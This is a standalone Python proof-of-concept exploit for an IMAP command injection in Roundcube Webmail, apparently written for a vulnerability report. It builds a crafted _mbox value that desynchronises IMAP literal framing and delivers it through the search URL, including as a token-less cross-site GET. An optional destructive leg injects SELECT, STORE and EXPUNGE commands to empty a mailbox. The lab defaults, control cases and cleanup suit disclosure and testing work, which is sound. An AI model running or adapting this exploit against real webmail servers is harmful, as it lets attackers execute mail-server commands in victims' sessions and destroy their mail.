#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# Requirements: python3 (3.8+).  Third-party: requests  [pip install requests].  Everything else is stdlib.
"""
Roundcube Webmail -- IMAP command injection through IMAP literal framing
desynchronisation in `rcube_imap_generic::putLineC()`, reached via `_mbox`.

    CWE-93 -> CWE-77 (command injection into the IMAP protocol stream)

Self-contained PoC -- no imports from any other file.  Reproduces, end to end:

  A0  _mbox = "INBOX"                        control: nothing happens
  A1  _mbox = "X\\r\\nA099 CREATE <S1>"       control: CR/LF but NO inner {n} marker
                                             => the value stays a quoted string, no literal,
                                                no desync, NO injection
  A2  _mbox = payload(CREATE <S2>)           the sentinel folder IS created   (injection)
  A3  A2 replayed as a plain CROSS-SITE top-level GET
      (session cookie only, no `_token`, Referer: evil.example) -> sentinel created
  A4  payload(CREATE <S4>, CREATE <S5>)      BOTH commands execute
  A5  the URL is built by a client that NEVER authenticates
                                             -> sentinel created in the victim's session
  A6  --destructive: the payload selects a private mailbox and empties it
      (STORE 1:* +FLAGS (\\Deleted) + EXPUNGE) -> 3 messages become 0

The algebra (verified against the wire):
    value = "{1}\\r\\n" * k + tail        tail = <commands, each CRLF-terminated> + filler
    N     = 5k + len(tail)                declared by escape()
    sent  = 6k + len(tail)                every inner marker grew by the '+'
    spill = k bytes = "\\n" + tail        when k = len(tail) + 1
=> the bare LF ends the broken command line and every CRLF-separated line of tail is executed by
   the mail server as its own tagged IMAP command.

Verification status
  This file is the standalone form of the PoC that produced the recorded wire capture and folder
  oracle quoted in REPORT.md section 10 (official Roundcube 1.7.4, container `rcprod2-mail`,
  nginx + php-fpm + Dovecot).  The payload builder, the carrier and the oracles are unchanged.
  Legs A0-A5 are the recorded ones; A6 (--destructive) is the destructive variant, which only ever
  touches a mailbox this script creates and populates itself.

Preconditions to reproduce
  1. A logged-in Roundcube session for --victim (--password).
  2. IMAP reachable for the oracle (--imap-host/--imap-port).
  3. The mail server advertises LITERAL+ or LITERAL- (Dovecot: yes by default).

Footprint: creates folders prefixed --prefix and deletes them again on exit.

Usage
  python3 poc.py
  python3 poc.py --url http://127.0.0.1:8083 --victim bob@lab.local --password Bob123! --imap-port 1146
  python3 poc.py --destructive            # additionally proves data destruction (A6)
  python3 poc.py --help
"""
import argparse
import imaplib
import os
import re
import ssl
import sys
import time
import urllib.parse

import requests

try:
    requests.packages.urllib3.disable_warnings()
except Exception:
    pass


# --------------------------------------------------------------------------- #
#  payload construction
# --------------------------------------------------------------------------- #
def payload(commands, filler="x"):
    """Build the `_mbox` value whose tail spills out of the IMAP literal."""
    tail = "".join(c + "\r\n" for c in commands) + filler
    k = len(tail) + 1
    return "{1}\r\n" * k + tail, k, len(tail)


# --------------------------------------------------------------------------- #
#  web session
# --------------------------------------------------------------------------- #
class Webmail:
    def __init__(self, base, user, password):
        self.base = base.rstrip("/")
        self.user, self.password = user, password
        self.s = requests.Session()
        self.s.verify = False
        self.token = None

    def _token_from(self, t):
        m = (re.search(r'"request_token":"([^"]+)"', t)
             or re.search(r'name="_token"\s+value="([^"]+)"', t))
        if m:
            self.token = m.group(1)
        return self.token

    def get(self, path, **kw):
        kw.setdefault("timeout", 30)
        r = self.s.get(self.base + path, **kw)
        self._token_from(r.text)
        return r

    def post(self, path, data=None, **kw):
        data = dict(data or {})
        if self.token:
            data.setdefault("_token", self.token)
        kw.setdefault("timeout", 30)
        r = self.s.post(self.base + path, data=data, **kw)
        self._token_from(r.text)
        return r

    def login(self):
        self.get("/")
        return self.post("/?_task=login", {
            "_token": self.token, "_task": "login", "_action": "login",
            "_timezone": "_default_", "_url": "",
            "_user": self.user, "_pass": self.password,
        }, allow_redirects=True)

    def authenticated(self):
        return '"task":"mail"' in self.get("/?_task=mail").text

    def search(self, mbox, q="hello", headers=None):
        url = "/?" + urllib.parse.urlencode({"_task": "mail", "_action": "search",
                                             "_q": q, "_mbox": mbox})
        return self.s.get(self.base + url, headers=headers or {}, allow_redirects=False)


# --------------------------------------------------------------------------- #
#  IMAP oracle
# --------------------------------------------------------------------------- #
def _tls():
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    return ctx


class Imap:
    def __init__(self, host, port, user, password):
        self.host, self.port, self.user, self.password = host, port, user, password

    def _connect(self):
        M = imaplib.IMAP4(self.host, self.port)
        try:
            M.starttls(_tls())
        except Exception:
            pass
        M.login(self.user, self.password)
        return M

    def folders(self):
        """Fresh connection each time: Dovecot caches LIST/SELECT for minutes, which produced a
        false negative in the first attempt at this sink."""
        M = self._connect()
        try:
            return [l.decode().rsplit(" ", 1)[-1].strip('"') for l in M.list()[1]]
        finally:
            M.logout()

    def create(self, name):
        M = self._connect()
        try:
            M.create(name)
        finally:
            M.logout()

    def append(self, folder, n, marker):
        M = self._connect()
        try:
            for i in range(n):
                msg = (f"From: t@lab.local\r\nTo: {self.user}\r\n"
                       f"Subject: {marker}-{i}\r\n\r\nbody\r\n").encode()
                M.append(folder, None, imaplib.Time2Internaldate(time.time() + i), msg)
        finally:
            M.logout()

    def count(self, folder):
        M = self._connect()
        try:
            typ, d = M.select(folder, readonly=True)
            if typ != "OK":
                return -1
            typ, d = M.search(None, "ALL")
            return len(d[0].split()) if d and d[0] else 0
        finally:
            M.logout()

    def delete_matching(self, prefix):
        for n in self.folders():
            if n.startswith(prefix):
                M = self._connect()
                try:
                    M.delete(n)
                finally:
                    M.logout()


# --------------------------------------------------------------------------- #
def main():
    ap = argparse.ArgumentParser(description=__doc__,
                                 formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--url", default="http://127.0.0.1:8083")
    ap.add_argument("--victim", default="bob@lab.local")
    ap.add_argument("--password", default="Bob123!")
    ap.add_argument("--imap-host", default="127.0.0.1")
    ap.add_argument("--imap-port", type=int, default=1146)
    ap.add_argument("--prefix", default="P22")
    ap.add_argument("--destructive", action="store_true",
                    help="also run leg A6 (empties a mailbox this script creates)")
    args = ap.parse_args()

    tag = str(int(time.time()))[-6:]
    pre = args.prefix
    imap = Imap(args.imap_host, args.imap_port, args.victim, args.password)
    web = Webmail(args.url, args.victim, args.password)

    print(f"[*] target = {args.url}   victim = {args.victim}")
    print(f"[*] imap   = {args.imap_host}:{args.imap_port}   tag = {tag}\n")

    web.login()
    if not web.authenticated():
        print("[!] victim login failed -- check --victim/--password/--url")
        return 2
    print("[*] victim session established (asserted)")

    imap.delete_matching(pre)
    print(f"[*] baseline folders: {imap.folders()}")
    res = {}

    # ---------------------------------------------------------------- A0 ----
    r = web.search("INBOX")
    res["A0"] = f"{pre}CTRL{tag}" in imap.folders()
    print(f"\n[A0] benign _mbox='INBOX'                    HTTP {r.status_code}  injected={res['A0']}")

    # ---------------------------------------------------------------- A1 ----
    s1 = f"{pre}CRLF{tag}"
    r = web.search(f"X\r\nA099 CREATE {s1}")
    res["A1"] = s1 in imap.folders()
    print(f"[A1] CRLF but no inner marker              HTTP {r.status_code}  injected={res['A1']}")

    # ---------------------------------------------------------------- A2 ----
    s2 = f"{pre}INJ{tag}"
    v2, k2, l2 = payload([f"A099 CREATE {s2}"])
    r = web.search(v2)
    res["A2"] = s2 in imap.folders()
    print(f"[A2] payload(k={k2}, tail={l2})              HTTP {r.status_code}  injected={res['A2']}  -> {s2}")

    # ---------------------------------------------------------------- A3 ----
    s3 = f"{pre}XSITE{tag}"
    v3, _, _ = payload([f"A099 CREATE {s3}"])
    r = web.search(v3, headers={"Referer": "https://evil.example/index.html",
                                "Sec-Fetch-Site": "cross-site",
                                "Sec-Fetch-Mode": "navigate",
                                "Sec-Fetch-Dest": "document",
                                "User-Agent": "Mozilla/5.0 (victim browser)"})
    res["A3"] = s3 in imap.folders()
    print(f"[A3] cross-site top-level GET, no _token   HTTP {r.status_code}  injected={res['A3']}  -> {s3}")
    print(f"     cookies carried: {list(web.s.cookies.keys())}")

    # ---------------------------------------------------------------- A4 ----
    s4, s5 = f"{pre}SEQa{tag}", f"{pre}SEQb{tag}"
    v4, k4, _ = payload([f"A099 CREATE {s4}", f"A100 CREATE {s5}"])
    r = web.search(v4)
    have = imap.folders()
    res["A4"] = (s4 in have) and (s5 in have)
    print(f"[A4] two commands in one request (k={k4})   HTTP {r.status_code}  injected={res['A4']}")

    # ---------------------------------------------------------------- A5 ----
    s6 = f"{pre}XUSR{tag}"
    v6, _, _ = payload([f"A099 CREATE {s6}"])
    # the attacker never authenticates: the URL is built by a clean client and delivered
    # with the victim's cookie only
    anon = Webmail(args.url, args.victim, args.password)      # never calls login()
    url6 = anon.base + "/?" + urllib.parse.urlencode({"_task": "mail", "_action": "search",
                                                      "_q": "hello", "_mbox": v6})
    r = web.s.get(url6, headers={"Referer": "https://evil.example/"}, allow_redirects=False)
    res["A5"] = s6 in imap.folders()
    print(f"[A5] URL built by unauthenticated client  HTTP {r.status_code}  injected={res['A5']}  -> {s6}")

    # ---------------------------------------------------------------- A6 ----
    res["A6"] = None
    if args.destructive:
        print("\n[A6] DESTRUCTIVE: empty a mailbox through the injected command stream")
        # A mailbox THIS script creates and populates.  Nothing else is touched, and the
        # spilled command stream explicitly SELECTs it first, so the STORE/EXPUNGE can only
        # ever act on it.  The victim's INBOX is counted before and after as a collateral check.
        dst = f"{pre}DST{tag}"
        inbox_before = imap.count("INBOX")
        imap.create(dst)
        imap.append(dst, 3, f"{pre}mark")
        before = imap.count(dst)

        cmds = [f'A110 SELECT "{dst}"', "A111 STORE 1:* +FLAGS (\\Deleted)", "A112 EXPUNGE"]

        # control: the identical payload with CR/LF stripped -> no literal, no desync
        flat, _, _ = payload(cmds)
        web.search(flat.replace("\r\n", "").replace("\r", "").replace("\n", ""))
        after_ctl = imap.count(dst)

        # attack: the same commands with CR/LF
        v7, k7, _ = payload(cmds)
        web.search(v7)
        after_atk = imap.count(dst)
        inbox_after = imap.count("INBOX")

        res["A6"] = (after_atk == 0) and (after_ctl == before)
        print(f"     mailbox {dst}: before={before}  after control={after_ctl}  after attack={after_atk}")
        print(f"     injected SELECT+STORE+EXPUNGE emptied it: {after_atk == 0}")
        print(f"     collateral check -- victim INBOX: {inbox_before} -> {inbox_after} "
              f"(must be unchanged)")

    # ------------------------------------------------------------- verdict --
    print("\n" + "=" * 76)
    for k in ["A0", "A1", "A2", "A3", "A4", "A5"] + (["A6"] if args.destructive else []):
        print(f"  {k:<3} injected: {res[k]}")
    print("=" * 76)
    controls_clean = (res["A0"] is False) and (res["A1"] is False)
    verified = res["A2"] and res["A3"] and res["A4"] and res["A5"]
    if args.destructive:
        verified = verified and bool(res["A6"])
    print("VERDICT:", "IMAP COMMAND INJECTION CONFIRMED (token-less cross-site GET)"
          if (controls_clean and verified) else "not reproduced")

    imap.delete_matching(pre)
    print("[*] cleaned up:", imap.folders())
    return 0 if (controls_clean and verified) else 1


if __name__ == "__main__":
    sys.exit(main())
